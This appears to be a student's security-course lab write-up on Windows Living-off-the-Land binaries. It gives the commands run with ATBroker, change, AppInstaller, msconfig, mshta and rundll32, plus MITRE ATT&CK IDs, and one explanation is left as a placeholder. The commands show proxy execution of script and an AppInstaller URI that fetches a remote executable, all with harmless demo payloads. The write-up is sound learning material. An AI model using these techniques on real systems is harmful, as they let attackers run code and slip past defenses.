## [Main DOC😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-3-%E2%80%90-Living-off-the-Land)

### 1: 🌻`Atbroker.exe`🌻
* The exact command you ran:
   *  `ATBroker.exe /start malware`
* a screenshot of YOUR output:

<img width="341" height="117" alt="image" src="https://github.com/user-attachments/assets/9df75005-c39e-46fb-b4d2-8f2e15684495" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * EXPLAIN
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)

### 2: 🌻`change.exe`🌻
* The exact command you ran:
   *  `change.exe champuser`
* a screenshot of YOUR output:

<img width="734" height="188" alt="image" src="https://github.com/user-attachments/assets/6161d259-7ab8-47bd-b9f8-0cfb53113ee4" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * If an attacker uses change.exe they can gain the ability to perform System Binary Proxy Execution.
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [source](https://lolbas-project.github.io/lolbas/Binaries/Change/)

### 3: 🌻`AppInstaller.exe`🌻
* The exact command you ran:
   *  `start ms-appinstaller://?source=https://www.example.org/file.exe`
* a screenshot of YOUR output:

<img width="586" height="64" alt="image" src="https://github.com/user-attachments/assets/d6adfa07-58a1-4f22-88bf-69ed5ef7f50e" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Allows attackers to bypass built-in browser warnings and security filters like Microsoft Defender SmartScreen when tricking users into installing malicious software.
* The MITRE ATT&CK technique ID:
    * Ingress Tool Transfer: **T1105**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/AppInstaller/)

### 4: 🌻`msconfig.exe`🌻
* The exact command you ran:
  * `msconfig.exe`

* a screenshot of YOUR output:

<img width="553" height="295" alt="image" src="https://github.com/user-attachments/assets/3cf45800-e5bb-4017-808c-e1dbaca65fa4" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers can use `msconfig` to disable security tools and modify startup items.
* The MITRE ATT&CK technique ID:
    * **T1562**


### 5: 🌻`mshta.exe`🌻
1. The exact command you ran:
   *  `mshta.exe vbscript:Execute("MsgBox ""Hello"":close")`
2. a screenshot of YOUR output:

<img width="512" height="215" alt="image" src="https://github.com/user-attachments/assets/7ad0f0de-a33a-4d9d-93de-ae21a137466d" />

***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * This command allows attackers to execute VBScript through a legitimate Windows binary.
4. The MITRE ATT&CK technique ID:
    * **T1218.005**

### 6: 🌻`rundll32.exe`🌻
1. The exact command you ran:
   *  `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert("test")`
2. a screenshot of YOUR output:
<img width="610" height="86" alt="image" src="https://github.com/user-attachments/assets/3e97fd2f-8470-4b5d-9b28-54376b5fc921" />


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * This command allows attackers to execute code through a legitimate DLL loader.
4. The MITRE ATT&CK technique ID:
    * **T1218.011**
